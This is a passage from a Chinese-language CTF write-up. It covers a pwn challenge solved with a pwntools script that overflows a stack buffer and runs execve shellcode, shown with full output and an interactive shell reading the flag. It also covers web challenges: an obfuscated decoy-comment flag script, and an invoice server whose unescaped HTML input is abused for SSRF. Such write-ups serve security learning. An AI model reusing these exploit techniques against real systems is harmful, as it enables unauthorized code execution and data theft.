    data = unhex(io.recv(0x80))

    rbp_caller = u64(data[0x20:0x28])
    ret1 = u64(data[0x28:0x30])

    log.success('rbp_caller = %#x' % rbp_caller)
    log.success('ret1 = %#x' % ret1)

    sc = asm(shellcraft.sh())

    buf_addr = rbp_caller - 0x38

    payload  = b'A' * 0x28
    payload += p64(buf_addr + 0x30)
    payload += sc

    io.recvuntil(b'Say something: ')

    send(payload)

    interactive()


if __name__ == "__main__":
    main()
```

输出如下：

```bash
❯ python exp.py
[*] '/home/halfcity/Desktop/asm/chal'
    Arch:       amd64-64-little
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
[+] Opening connection to 127.0.0.1 on port 34155: Done
[DEBUG] Received 0x5e bytes:
    b'Qop invites you on an assembly adventure.\n'
    b'Come and feel the charm of assembly!\n'
    b'Say something: '
[DEBUG] Sent 0x1 bytes:
    b'A'
[DEBUG] Received 0x90 bytes:
    b'410000000000000000000000000000000000000000000000000000000000000078c43cbefe7f00003f1040000000000078c43cbefe7f00000000000000000000\n'
    b'Say something: '
[+] rbp_caller = 0x7ffebe3cc478
[+] ret1 = 0x40103f
[DEBUG] cpp -Wno-unused-command-line-argument -C -nostdinc -undef -P -I/usr/lib/python3/dist-packages/pwnlib/data/includes
[DEBUG] Assembling
    .section .shellcode,"awx"
    .global _start
    .global __start
    _start:
    __start:
    .intel_syntax noprefix
    .p2align 0
        /* execve(path='/bin///sh', argv=['sh'], envp=0) */
        /* push b'/bin///sh\x00' */
        push 0x68
        mov rax, 0x732f2f2f6e69622f
        push rax
        mov rdi, rsp
        /* push argument array ['sh\x00'] */
        /* push b'sh\x00' */
        push 0x1010101 ^ 0x6873
        xor dword ptr [rsp], 0x1010101
        xor esi, esi /* 0 */
        push rsi /* null terminate */
        push 8
        pop rsi
        add rsi, rsp
        push rsi /* 'sh\x00' */
        mov rsi, rsp
        xor edx, edx /* 0 */
        /* call execve() */
        push 59 /* 0x3b */
        pop rax
        syscall
[DEBUG] Using cached assembly output from '/home/halfcity/.cache/.pwntools-cache-3.13/asm-cache/99cb4b07dea4b242573197a57eaac16709adb122'
[*] sending payload: b'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAp\xc4<\xbe\xfe\x7f\x00\x00jhH\xb8/bin///sPH\x89\xe7hri\x01\x01\x814$\x01\x01\x01\x011\xf6Vj\x08^H\x01\xe6VH\x89\xe61\xd2j;X\x0f\x05'
[DEBUG] Sent 0x60 bytes:
    00000000  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41 41  │AAAA│AAAA│AAAA│AAAA│
    *
    00000020  41 41 41 41  41 41 41 41  70 c4 3c be  fe 7f 00 00  │AAAA│AAAA│p·<·│····│
    00000030  6a 68 48 b8  2f 62 69 6e  2f 2f 2f 73  50 48 89 e7  │jhH·│/bin│///s│PH··│
    00000040  68 72 69 01  01 81 34 24  01 01 01 01  31 f6 56 6a  │hri·│··4$│····│1·Vj│
    00000050  08 5e 48 01  e6 56 48 89  e6 31 d2 6a  3b 58 0f 05  │·^H·│·VH·│·1·j│;X··│
    00000060
[+] payload sent
[*] try to interactive with target...
[*] Switching to interactive mode
[DEBUG] Received 0x81 bytes:
    b'4141414141414141414141414141414141414141414141414141414141414141414141414141414170c43cbefe7f00006a6848b82f62696e2f2f2f73504889e7\n'
4141414141414141414141414141414141414141414141414141414141414141414141414141414170c43cbefe7f00006a6848b82f62696e2f2f2f73504889e7
$ env
[DEBUG] Sent 0x4 bytes:
    b'env\n'
[DEBUG] Received 0xe bytes:
    b'PWD=/home/ctf\n'
PWD=/home/ctf
$ cat /flag
[DEBUG] Sent 0xa bytes:
    b'cat /flag\n'
[DEBUG] Received 0x26 bytes:
    b'cat: /flag: No such file or directory\n'
cat: /flag: No such file or directory
$ ls
[DEBUG] Sent 0x3 bytes:
    b'ls\n'
[DEBUG] Received 0xa bytes:
    b'chal\n'
    b'flag\n'
chal
flag
$ cat flag
[DEBUG] Sent 0x9 bytes:
    b'cat flag\n'
[DEBUG] Received 0x2b bytes:
    b'flag{27059ea7-d0f1-3ea8-f796-19b06f224241}\n'
flag{27059ea7-d0f1-3ea8-f796-19b06f224241}
$
```

```txt
flag{27059ea7-d0f1-3ea8-f796-19b06f224241}
```

## Web

### **[简单]签到**

![](https://img.halfcity.top/2026/12/14/304e6c5e63cbbbfa7df1f3cb2e734b85.avif)

![](https://img.halfcity.top/2026/12/14/bac5033244d73ab75fc283a7cec41461.avif)

```js
(function (_0x16fdc1, _0x54451c) {
  const _0x19f022 = _0x16fdc1();
  while (true) {
    try {
      const _0x18365b = parseInt(a0_0x4db2(274, ']wYp')) / 1 + parseInt(a0_0x4db2(391, 'MQwc')) / 2 * (parseInt(a0_0x4db2(367, 'CUhD')) / 3) + parseInt(a0_0x4db2(510, '[73C')) / 4 + parseInt(a0_0x4db2(497, '$aE3')) / 5 + parseInt(a0_0x4db2(265, 'RyYi')) / 6 * (parseInt(a0_0x4db2(364, 'f)Vr')) / 7) + parseInt(a0_0x4db2(330, '!(Av')) / 8 * (parseInt(a0_0x4db2(352, 'Lpty')) / 9) + -parseInt(a0_0x4db2(537, 'AecQ')) / 10;
      if (_0x18365b === _0x54451c) {
        break;
      } else {
        _0x19f022.push(_0x19f022.shift());
      }
    } catch (_0x4c3153) {
      _0x19f022.push(_0x19f022.shift());
    }
  }
})(a0_0x2d73, 935972);
function a0_0x4fd968(_0x426cb2, _0x443b6a, _0x497df4, _0x5d4706, _0x5eb18f) {
  return a0_0x4db2(_0x5d4706 - 0x3aa, _0x5eb18f);
}
function a0_0x251ae7(_0x4b0c46, _0x3b2842, _0x56a279, _0x405ec5, _0x2c69af) {
  return a0_0x4db2(_0x405ec5 + 0x208, _0x4b0c46);
}
function a0_0x4db2(_0x434d3f, _0x3f8f77) {
  _0x434d3f = _0x434d3f - 263;
  const _0x3c6127 = a0_0x2d73();
  let _0x4d79f8 = _0x3c6127[_0x434d3f];
  if (a0_0x4db2.MIcfhW === undefined) {
    var _0x536acb = function (_0x3f37ed) {
      let _0x1237cc = '';
      let _0x3052de = '';
      let _0x3a600f = _0x1237cc + _0x536acb;
      let _0x17e5a5 = ('' + function () {
        return 0;
      }).indexOf("\n") !== -1;
      let _0x10c4fe = 0;
      let _0x39b84e;
      let _0x2545f6;
      for (let _0x2410a6 = 0; _0x2545f6 = _0x3f37ed.charAt(_0x2410a6++); ~_0x2545f6 && (_0x39b84e = _0x10c4fe % 4 ? _0x39b84e * 64 + _0x2545f6 : _0x2545f6, _0x10c4fe++ % 4) ? _0x1237cc += _0x17e5a5 || _0x3a600f.charCodeAt(_0x2410a6 + 10) - 10 !== 0 ? String.fromCharCode(255 & _0x39b84e >> (-2 * _0x10c4fe & 6)) : _0x10c4fe : 0) {
        _0x2545f6 = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/='.indexOf(_0x2545f6);
      }
      let _0x2a7e90 = 0;
      for (let _0x45f9d8 = _0x1237cc.length; _0x2a7e90 < _0x45f9d8; _0x2a7e90++) {
        _0x3052de += '%' + ('00' + _0x1237cc.charCodeAt(_0x2a7e90).toString(16)).slice(-2);
      }
      return decodeURIComponent(_0x3052de);
    };
    const _0x233452 = function (_0x2501d4, _0x3ad133) {
      let _0x4793cb = [];
      let _0x3486e0 = 0;
      let _0x2b3894;
      let _0x3f7d7a = '';
      _0x2501d4 = _0x536acb(_0x2501d4);
      let _0x459fde;
      for (_0x459fde = 0; _0x459fde < 256; _0x459fde++) {
        _0x4793cb[_0x459fde] = _0x459fde;
      }
      for (_0x459fde = 0; _0x459fde < 256; _0x459fde++) {
        _0x3486e0 = (_0x3486e0 + _0x4793cb[_0x459fde] + _0x3ad133.charCodeAt(_0x459fde % _0x3ad133.length)) % 256;
        _0x2b3894 = _0x4793cb[_0x459fde];
        _0x4793cb[_0x459fde] = _0x4793cb[_0x3486e0];
        _0x4793cb[_0x3486e0] = _0x2b3894;
      }
      _0x459fde = 0;
      _0x3486e0 = 0;
      for (let _0x1e3d93 = 0; _0x1e3d93 < _0x2501d4.length; _0x1e3d93++) {
        _0x459fde = (_0x459fde + 1) % 256;
        _0x3486e0 = (_0x3486e0 + _0x4793cb[_0x459fde]) % 256;
        _0x2b3894 = _0x4793cb[_0x459fde];
        _0x4793cb[_0x459fde] = _0x4793cb[_0x3486e0];
        _0x4793cb[_0x3486e0] = _0x2b3894;
        _0x3f7d7a += String.fromCharCode(_0x2501d4.charCodeAt(_0x1e3d93) ^ _0x4793cb[(_0x4793cb[_0x459fde] + _0x4793cb[_0x3486e0]) % 256]);
      }
      return _0x3f7d7a;
    };
    a0_0x4db2.TPolom = _0x233452;
    a0_0x4db2.BiRjQo = {};
    a0_0x4db2.MIcfhW = true;
  }
  const _0x258dc1 = _0x3c6127[0];
  if (a0_0x4db2.ogkBCP !== _0x258dc1) {
    a0_0x4db2.BiRjQo = {};
    a0_0x4db2.ogkBCP = _0x258dc1;
  }
  const _0x4f21fb = a0_0x4db2.BiRjQo[_0x434d3f];
  if (_0x4f21fb === undefined) {
    if (a0_0x4db2.LNVZfy === undefined) {
      const _0x546657 = function (_0x260142) {
        this.bdFfWL = _0x260142;
        this.LrvlLh = [1, 0, 0];
        this.FFPVxS = function () {
          return 'newState';
        };
        this.ABFzOy = "\\w+ *\\(\\) *{\\w+ *";
        this.MBudnA = "['|\"].+['|\"];? *}";
      };
      _0x546657.prototype.LJwgzd = function () {
        const _0x256315 = new RegExp(this.ABFzOy + this.MBudnA);
        const _0x56dec7 = _0x256315.test(this.FFPVxS.toString()) ? --this.LrvlLh[1] : --this.LrvlLh[0];
        return this.cGjPZX(_0x56dec7);
      };
      _0x546657.prototype.cGjPZX = function (_0x2a035f) {
        if (!Boolean(~_0x2a035f)) {
          return _0x2a035f;
        }
        return this.ZwmLAo(this.bdFfWL);
      };
      _0x546657.prototype.ZwmLAo = function (_0x45b051) {
        let _0x1acca7 = 0;
        for (let _0x25ad04 = this.LrvlLh.length; _0x1acca7 < _0x25ad04; _0x1acca7++) {
          this.LrvlLh.push(Math.round(Math.random()));
          _0x25ad04 = this.LrvlLh.length;
        }
        return _0x45b051(this.LrvlLh[0]);
      };
      if (('' + function () {
        return 0;
      }).indexOf("\n") === -1) {
        new _0x546657(a0_0x4db2).LJwgzd();
      }
      a0_0x4db2.LNVZfy = true;
    }
    _0x4d79f8 = a0_0x4db2.TPolom(_0x4d79f8, _0x3f8f77);
    a0_0x4db2.BiRjQo[_0x434d3f] = _0x4d79f8;
  } else {
    _0x4d79f8 = _0x4f21fb;
  }
  return _0x4d79f8;
}
const fakeWords = ["fake", "wrong", "nope", "try_again", "nice_try", "not_here", "keep_looking", "almost", "so_close", "decoy", "honeypot", "red_herring", "wrong_flag", "not_the_flag", "fake_flag", "you_wish", "lol_nope", "trick", "bait", "wrong_one"];
function a0_0x291d4b(_0x5602be, _0x257500, _0x525b7e, _0x42deac, _0x5388a4) {
  return a0_0x4db2(_0x257500 + 0x3cd, _0x5388a4);
}
const flagNoiseSymbols = Array.from("aAbBcCdD01357@#$%&*+=~:;!?_⟡♜⚗↗◼☍ᦞ🧬🧪");
function randomString(_0x59d9d1, _0x2084f4) {
  let _0x32d787 = '';
  for (let _0x31ae00 = 0; _0x31ae00 < _0x59d9d1; _0x31ae00++) {
    _0x32d787 += _0x2084f4[Math.floor(Math.random() * _0x2084f4.length)];
  }
  return _0x32d787;
}
function mutateComments() {
  const _0x355c98 = function () {
    let _0x182620 = true;
    return function (_0x4237b7, _0x3d5e24) {
      const _0x1046bf = _0x182620 ? function () {
        if (_0x3d5e24) {
          const _0x461afa = _0x3d5e24.apply(_0x4237b7, arguments);
          _0x3d5e24 = null;
          return _0x461afa;
        }
      } : function () {};
      _0x182620 = false;
      return _0x1046bf;
    };
  }();
  const _0x4bf271 = _0x355c98(this, function () {
    if (_0x4bf271.bind().toString().indexOf("\n") !== -1) {
      return;
    }
    return _0x4bf271.toString().search("(((.+)+)+)+$").toString().constructor(_0x4bf271).search("(((.+)+)+)+$");
  });
  _0x4bf271();
  const _0x5c2886 = document.createTreeWalker(document, NodeFilter.SHOW_COMMENT);
  const _0x54ae5 = [];
  while (_0x5c2886.nextNode()) {
    if (_0x5c2886.currentNode.nodeValue.includes("redrock{")) {
      _0x54ae5.push(_0x5c2886.currentNode);
    }
  }
  _0x54ae5.forEach(_0x36c09c => _0x36c09c.remove());
  const _0x232935 = Math.floor(Math.random() * 100) + 1;
  const _0x20d9e0 = Math.floor(Math.random() * _0x232935);
  const _0x3e9b06 = document.documentElement;
  for (let _0x1c907e = 0; _0x1c907e < _0x232935; _0x1c907e++) {
    if (_0x1c907e === _0x20d9e0) {
      document.insertBefore(document.createComment(" ".concat("redrock{CAtch_th3-MUt@T1NG_COmmeNT_bEfOr3_lt-mov3s561|C0PY_th3_WH0LE_cOmmENt_#%&*+=~:;l?-∑≠⌘⟡♜⚗↗◼☍ᦞ🧬🧪1b49f1c58}", " ")), _0x3e9b06);
    }
    const _0x2f1bec = fakeWords[Math.floor(Math.random() * fakeWords.length)];
    const _0x389412 = randomString(64, flagNoiseSymbols);
    const _0x2fd4b1 = randomString(32, "abcdefghijklmnopqrstuvwxyz0123456789");
    const _0x36a829 = " redrock{".concat(_0x2f1bec, '_').concat(_0x389412, "} ").concat(_0x2fd4b1, " ");
    document.insertBefore(document.createComment(_0x36a829), _0x3e9b06);
  }
}
function a0_0x21f4b3(_0x36f67d, _0x1ef146, _0x2ecd57, _0x4e439e, _0xeef08f) {
  return a0_0x4db2(_0x4e439e - 0x289, _0xeef08f);
}
document.addEventListener("contextmenu", _0x34daf6 => {
  _0x34daf6.preventDefault();
});
document.addEventListener("keydown", _0x1d830e => {
  const _0x4809b6 = _0x1d830e.keyCode;
  if (_0x4809b6 === 123 || _0x1d830e.ctrlKey && _0x1d830e.shiftKey && [73, 74, 67].includes(_0x4809b6) || _0x1d830e.ctrlKey && _0x4809b6 === 85) {
    _0x1d830e.preventDefault();
  }
});
function a0_0xf35015(_0x535dc8, _0x406b07, _0x134f7b, _0x4c8cd5, _0x306e97) {
  return a0_0x4db2(_0x535dc8 - 0x118, _0x406b07);
}
mutateComments();
setInterval(mutateComments, 50);
function a0_0x2d73() {
  const _0x4edc88 = ['tSo6W5xdK8o+wLLzW5/cUG', 'aIfwW7XS', 'DcieWPRcGG', 'Amk4gSkmqq', 'kxlcI8kCxG', 't8klaSkeqG', 'W6ZdI8kFbs4', 'W6VcVmoJrmkq', 'WPRdV8kBWQzK', 'WOZdPwWvzq', 'z8kFjSk5', 'WRVdVh3cHce', 'ffBcR8ktAa', 'W4dcTmkfWQu5', 'wqihjmom', 'nmkaWROgW6i', 'WPNdP8kO', 'WPRdHmoZade', 'l8kzx0hdTq', 'yCkiWOZcJCkz', 'nmkAWQyxW6y', 'jmksuW', 'nCk+qLpdLa', 'WQddS1SOvG', 'WPZdMCoBiW', 'Bu8yWP3cJW', 'e8k1WQ0HW7O', 'WR7dPNSBW7O', 'WOJcQIK', 'W4nzWRm4rKNdKcldQCo7WPZcQCoD', 'CrjXW7ddOG', 'wg0nWOJcLq', 'B8keoCkOyG', 'WOLsuCoUaq', 'DbL8W7VdOW', 'Fmk1WR7dHK8', 'wSoIWQu', 'W6NdMSowW6rm', 'rmkxWPtdPee', 'W6JcS8oMCSkq', 'WPmBW7v+eG', 'yCk8WP7dGSk4', 'E2agpvRdSHy7W4hcHuKTW7m', 'AtNcMSkRW4m', 'zCkyl8kSza', 'EbLRW5VdVW', 'WRZdPCkRzmon', '4Osj4Pwc4PUX4AEV8k+1Nq', 'dSolWPn6WP0', 'avxcICkc', 'WRxdILhdJvS', 'AmkflSkOrG', 'aSkXnq', 'd13cL8kttq', 'dCkUWOJcLCo6', 'WQtcMCkKWQD5', 'xWqkfmov', 'DbL4', 'WP7dH8om', 'WPrUWPNdVt8', 'tCoZWRnlWPS', 'FL0brtS', 'W7RcIXVcOhe', 'WQZdLLddNKy', 'WPxdP8k7WOzk', 'WQ/dQhSCW7q', 'aX5uW6fp', 'WP48W5DnjG', 'W4Xxx8kJwG', 'WP/dNHHyjmo6lqafeSkFcHOb', 'vfWLWQJcGW', 'wHOoWOBcHW', 'W7jMW5tdT2C', 'nmkBWQyjW4G', 'td/dUmoSEa', 'WPXRDSog', 'W6DbEmo2bW', 'WOhcOtn2yq', 'W6JcLCowWOSl', 'WPxcISkcWRq', 'WPuTW6HHgG', 'zu4hWQBcGa', 'o8kkWROcW7C', 'd1dcMCkWDW', 'ExOfutC', 'WPm5W6nvW7i', 'WPpdMmoZmGa', 'W6NcMCorWQyF', 'W5RcGcDP', 'WODqsHBdUq', 'A8k1WRRdRSkH', 'w0qgWQJcLa', 'WOpcHSk5WOGD', 'WQ7cIXbCua', 'WOpdUNOisW', 'vvLmmeS', 'WPjVWOm', 'oSoYW5RcHSoN', 'WPhdQSonlqC', 'lh3cSCk1wa', 'W5dcQITtaMddVmoEsSoHWQtcLq', 'scldJSoUBW', 'W4tcVmo5W7qE', 't0DYiNK', 'xXKpWORcLa', 'uavOW7JdHG', 'WO3dL2tdSve', 'WP7cPmkNcbS', 'W7a2n8kjW4S', 'le0h', 'zwCTysq', 'fgOeW4Oe', 'WRNdJ17cKYy', 'W5VdG8obW78/', 'kZjprI0', 'W6tcISoDjMS', 'W67cLSoF', 'W6OCcCkjW6u', 'WOhdS3yiqa', 'WR3cJCkNW4NIIB4', 'WQFdLCkA', 'jdXAyHG', 'vrGsWOZcHW', 'mCoEWRDqWRS', 'WPBdTL4mEa', 'ymk8WPldN8kT', 'bCkibhe+', 'W7FcJSomECkM', 'WPhdHwa+Fq', 'W67cLSoCiMC', 'duDyW53cNSkkW7pcOfHM', 'ouJcPSkpDG', 'WPlcKCkrWQO', 'WO56CCo0mG', 'W5lcTmk7WP1w', 'WPBcPSkhWQrn', 'WRddJKpdG0C', 'b8kcWQdcLSoa', 'vvSo', 'jmoyW4tdO8oaW61pW4xdKSoPsvq', 'tHCpWO3cMG', 'lCkhWONcHmoI', 'W4XkuSkJtW', 'b1JcLCkj', 'sX0Ok8oz', 'WOBcGCkr', 'WOldRwSoxa', 'h8kTl1Gm', 'W5BcR3GADa', 'WQxcQW1BEG', 'BCkUjCkeCq', 'W5tcJbjmeq', 'u2WOAbG', 'W5BdKCkSoY4', 'umorWQ99WOq', 'bKSLW6ad', 'yuLRfMS', 'FmkeWPpcGmkD', 'v8kFWPNdGeq', 'eaPItZ0', 'WOpcSbn+Cq', 'wIzZW63dHq', 'vXmeWPNcQG', 'jCkkWRa6W6S', 'zSkdW77cHJy', 'AXBdVmoCl27dQb7dRmkxmCox', 'EmkiWO/cS8kF', 'cWz1W6fz', 'W7roW6ZdUvK', 'o2BcQSkUDa', 'eCkuv0ZdVW', 'y8kepSkbEq', 'CmkcWPJcTmkr', 'mCkjvf0', 'm1SNW5KC', 'WQtdNfddVKG', 'WOtdShCeuW', 'fXnvW6Ps', 'WOdcOmkHWPrt', 'iSovW4/cJ8kjWRLVW4BdOG', 'nCkoxMRdMG', 'W5PTW7JdNxO', 'W6xcSCoSkfa', 'WOKxqHxdRSo8W7bXAWdcQg85', 'xGilm8os', 'dvZcSSkZrq', 'W716W5ldT3u', 'WRBcSCkbirm', 'se0pWRxcIa', 'xmkMWQxdU2O', 'WPRdTMpcTW0', 'W74qiCkNW4K', 'W5LBaL/cVq', 'W4ddNmoDW6uLW5JcIHTYWPhdS8o1aa', 'WQhcR8k8WQHs', 'W4ZcNCkdz17cO8obyCkbCqbi', 'EXHTW5ldTW', 'FX5XW7m', 'W4/cMKumAq', 'W7NdMCk9bHy', 'hmk/WP7cI8oE', 'jmkhWR0dW7C', 'oCkaWRaaW5u', 'W7ddISkYhIu', 'W5zaW7tdNgi', 'FGnTW7VdNq', 'WQFdGCkA', '4OQA4OYb4P+44PU34PUr', 'W4v9WRDiW4u', 'WPdcHmkhWQjG', 'zNaiFdO', 'CCkOWQ/dJ1S', '8jUuH8ohWRxdHmoS', 'W5dcKdjEnW', 'W6NcJmo8iNK', 'WQxdICouar4', 'WRNdRgy', 'qCo1EwyRpLJcSNu', 'W5tcNe0iCW', 'WP5VWPa', 'kulcQCkEDa', 'etbEW6Hs', 'WPBdRSkNWQPm', 'FW/dQmoxzW', 'WP5VWPtdPs8', 'ESkdWOxcSSkc', 'ubmpWO7cGq', 'dmkEWQ/cL8oC', 'eCkKWPJcUmoH', 'n8osC8kvACkKWRFcJHi', 'W4lcLSkhWQzq', 'reLPgwe', 'cwpcK8kPpSkOW6JcQfhcP8kEW7RdVq', 'WOtdRxWgrG', 'CaZdTCkslq', 'W55laW', 'zCkFomk/Dq', 'Bh4prGS', 'nXLyW6nt', 'FNa3vYy', 'WP4AW4nPeq', 'W6tcL8owjh4', 'W77dICoiW7TEFCoYW4q6ihK4g8o/', 'nveB', 'nSkdWQea', 'WQNdPKymW6K', 'WP8wW45obW', 'oJHAyqm', 'DSkAWPZdGmkJ', 'leqNWQBcOGtcS8kbW5TmW5GGW6G', 'W4rXW7tdN2G', 'WOFcR8kJoaW', 'BSozz8karq', 'WO7dSx4', 'W5DSW7JdHgi', 'WPiQrSo8dG', 'AeeKW5GRW7aC', 'W4ZcQCoWWO02', 'sCkhj8kixG', 'ACoPW4lcN8o9', 'WOZcKmkMWQDe', 'h8kTp1el', 'W6ZcLmovkxa', 'WQldRSkloCoS', 'W5DnvCkGqG', 'W6xcJSo2WPCB', 'W6xcLmoQWPyk', 'wgzmj30', 'W4fxwq', 'W4JcISoWWQWg', 'ymkPWR7dL38', 'bSkTs0/dQa', 'WQFdKvJcVZO', 'W4TDDCkerG', 'WPVdGmowma', 'WRVdNCo1bJm', 'W6SMpCkI', 'WPL1WReiWRu', 'WOtdULKZW5C', 'imkDWRSlW6q', 'W5ddH8k1nZS', 'bSkXkuiC', 'WRtcQ8k1WOud', 'WRSlW74', 'fvybW4K9', 'jSkGWPmMW4i', 'ymk5WOBcKSkP', 'W7RcSmoSuG', '4OwE4Pwc4PIH4Aw+8kUeHW', 'WPWbW6HNhG', 'p2tcP8kbEG', 'u0vIe3O', 'WOJdVhiC', 'yWWqh8oP', 'WONcOSkVWPXe', 'cLu/W4ah', 'WRRcJCkFWQaa', 'FmkoWP3cRa', 'W4NdJ8oGid/dN8oo', 'DSk3WOC', 'itDt', 'AuDPga', 'W6BcMSoBi3O', 'W6Hfe0dcTG', 'WRxcTSk8WR8Y', 'W7/cK8okb8orW5BdHCoKsq', 'mNqkW7Ci', 'mCkdWRSkW7e', 'c8k5WOxcHmo+', 'W7VcTSoSvCks', 'W67dJmkzbYq', 'nCkoWR0r', 'WQFcISoDi20', 'yd46iSok', 'jCkoWRObW6W', 'W4nBWQbmW5q', 'WQZdUMa', 'W6dcJCo3WOSD', 'W49HWQfmW4m', 'WONdSgKc', 'FSkcWOddPmkd', 'cMK6W6GJ', 'WPFdP8odoWK', 'idXRyWa', 'W57cIu4jCG', 'hCk5ouyU', 'lbnZW5z0', 'WOr1WPldPZ8', 'W4vqumkY', 'w0WpWOlcKq', 'W7tdTCkihs4', 'W7RdP+kFLEkBP+kAQq', 'WOddT10Wzq'];
  a0_0x2d73 = function () {
    return _0x4edc88;
  };
  return a0_0x2d73();
}
```

注意到这一行：

```js
    if (_0x1c907e === _0x20d9e0) {
      document.insertBefore(document.createComment(" ".concat("redrock{CAtch_th3-MUt@T1NG_COmmeNT_bEfOr3_lt-mov3s561|C0PY_th3_WH0LE_cOmmENt_#%&*+=~:;l?-∑≠⌘⟡♜⚗↗◼☍ᦞ🧬🧪1b49f1c58}", " ")), _0x3e9b06);
    }
```

```txt
redrock{CAtch_th3-MUt@T1NG_COmmeNT_bEfOr3_lt-mov3s561|C0PY_th3_WH0LE_cOmmENt_#%&*+=~:;l?-∑≠⌘⟡♜⚗↗◼☍ᦞ🧬🧪1b49f1c58}
```

### **[简单]发票服务**

![](https://img.halfcity.top/2026/12/14/8d6647dc5bfc184c733ebb624c2a9f91.avif)

给了 server 的源码：

```js
const express = require("express");
const puppeteer = require("puppeteer");
const path = require("path");

const chromeArgs = [
  "--js-flags=--jitless",
  "--incognito",
  "--host-resolver-rules=MAP flag 127.0.0.1",
];

// Invoices
const app = express();
const PORT = 3000;

// Middleware
app.use(express.static("public"));
app.use(express.urlencoded({ extended: false }));
app.use(express.json());
app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

// Generate PDF invoice
app.post("/generate-invoice", async (req, res) => {
  try {
    const { name, item, cost, datePurchased } = req.body;

    if (!name || !item || !cost || !datePurchased) {
      return res.status(400).send("请填写所有采购信息");
    }

    const invoiceHTML = generateInvoiceHTML(
      name,
      item,
      parseFloat(cost),
      datePurchased,
    );

    let browser;
    try {
      browser = await puppeteer.launch({
        headless: true,
        args: chromeArgs,
      });

      const page = await browser.newPage();
      await page.setViewport({ width: 821, height: 1159 });
      await page.setContent(invoiceHTML, { waitUntil: "load" });

      const pdf = await page.pdf({
        format: "A4",
        printBackground: true,
        margin: 0,
      });

      res.contentType("application/pdf");
      res.setHeader(
        "Content-Disposition",
        `attachment; filename="invoice-${Date.now()}.pdf"`,
      );
      res.end(pdf);
    } finally {
      if (browser) {
        await browser.close();
      }
    }
  } catch (error) {
    res.status(500).send("发票生成失败");
  }
});

function generateInvoiceHTML(name, item, cost, datePurchased) {
  const invoiceNumber = Math.floor(Math.random() * 100000)
    .toString()
    .padStart(6, "0");
  const currentDate = new Date().toLocaleDateString("zh-CN", {
    year: "numeric",
    month: "long",
    day: "numeric",
  });

  return `
    <!DOCTYPE html>
    <html lang="zh-CN">
    <head>
      <meta charset="UTF-8">
      <title>采购发票 · RedrockCTF</title>
      <style>
        body {
          font-family: "Noto Sans CJK SC", "PingFang SC", "Microsoft YaHei", sans-serif;
          max-width: 800px;
          margin: 0 auto;
          padding: 20px;
          color: #333;
        }
        .header {
          text-align: center;
          margin-bottom: 30px;
          border-bottom: 2px solid #aa372b;
          padding-bottom: 20px;
        }
        .header h1 {
          margin: 0;
          font-size: 32px;
        }
        .invoice-details {
          display: flex;
          justify-content: space-between;
          margin-bottom: 30px;
          font-size: 14px;
        }
        .invoice-details div {
          flex: 1;
        }
        .invoice-details strong {
          display: block;
          margin-bottom: 5px;
        }
        .customer-info {
          margin-bottom: 30px;
          font-size: 14px;
        }
        .customer-info strong {
          display: block;
          margin-bottom: 5px;
        }
        table {
          width: 100%;
          border-collapse: collapse;
          margin-bottom: 30px;
        }
        table th {
          background-color: #f8f0e4;
          padding: 10px;
          text-align: left;
          border-bottom: 2px solid #aa372b;
          font-weight: bold;
        }
        table td {
          padding: 10px;
          border-bottom: 1px solid #ddd;
        }
        .text-right {
          text-align: right;
        }
        .total-section {
          display: flex;
          justify-content: flex-end;
          margin-bottom: 30px;
        }
        .total-section div {
          width: 300px;
        }
        .total-row {
          display: flex;
          justify-content: space-between;
          padding: 8px 0;
          border-bottom: 1px solid #ddd;
        }
        .total-row.final {
          border: none;
          border-top: 2px solid #333;
          font-size: 18px;
          font-weight: bold;
          padding-top: 10px;
        }
        .footer {
          text-align: center;
          font-size: 12px;
          color: #666;
          margin-top: 30px;
          padding-top: 20px;
          border-top: 1px solid #ddd;
        }
      </style>
    </head>
    <body>
      <div class="header">
        <p>RedrockCTF · 赛事财务</p>
        <h1>采购发票</h1>
      </div>

      <div class="invoice-details">
        <div>
          <strong>发票编号</strong>
          ${invoiceNumber}
        </div>
        <div>
          <strong>开票日期</strong>
          ${currentDate}
        </div>
      </div>

      <div class="customer-info">
        <strong>采购人</strong>
        ${name}
      </div>

      <table>
        <thead>
          <tr>
            <th>采购项目</th>
            <th class="text-right">单价（美元）</th>
            <th class="text-right">数量</th>
            <th class="text-right">金额（美元）</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td>${item}</td>
            <td class="text-right">$${cost.toFixed(2)}</td>
            <td class="text-right">1</td>
            <td class="text-right">$${cost.toFixed(2)}</td>
          </tr>
        </tbody>
      </table>

      <div class="total-section">
        <div>
          <div class="total-row">
            <span>小计</span>
            <span>$${cost.toFixed(2)}</span>
          </div>
          <div class="total-row">
            <span>税额（0%）</span>
            <span>$0.00</span>
          </div>
          <div class="total-row final">
            <span>合计</span>
            <span>$${cost.toFixed(2)}</span>
          </div>
        </div>
      </div>

      <div class="customer-info">
        <strong>采购日期</strong>
        ${datePurchased}
      </div>

      <div class="footer">
        <p>RedrockCTF 赛事采购记录</p>
      </div>
    </body>
    </html>
  `;
}

// Start server
app.listen(PORT, () => {
  console.log(`发票生成器已启动，监听端口 ${PORT}`);
});

```

```js
const http = require("http");

const FLAG = process.env.FLAG;
if (!FLAG) throw new Error("请提供实例的 FLAG 环境变量");
const PORT = 8081;
const HOST = "127.0.0.1";

const server = http.createServer((req, res) => {
  if (req.method === "GET" && req.url === "/flag") {
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8" });
    res.end(`<div><strong>FLAG:</strong> ${FLAG}</div>`);
    return;
  }
  res.writeHead(404, { "Content-Type": "text/plain; charset=utf-8" });
  res.end("未找到页面");
});

server.listen(PORT, HOST, () => {
  console.log(`Flag 服务已启动，监听端口 ${PORT}`);
});

```

SSTI 注入实现 SSRF

![](https://img.halfcity.top/2026/12/14/b31caf28c15101546c394ebe6fef921e.avif)

![](https://img.halfcity.top/2026/12/14/ddc4bf63619a08602904c151c97dd05d.avif)

```txt
flag{seaM1eS5_N3tWOrK_aCr0sS_relAX4tI0N20f9}
```

### **[简单]失物招领**

![](https://img.halfcity.top/2026/12/14/5f95c8275e99cde347978264fa152162.avif)

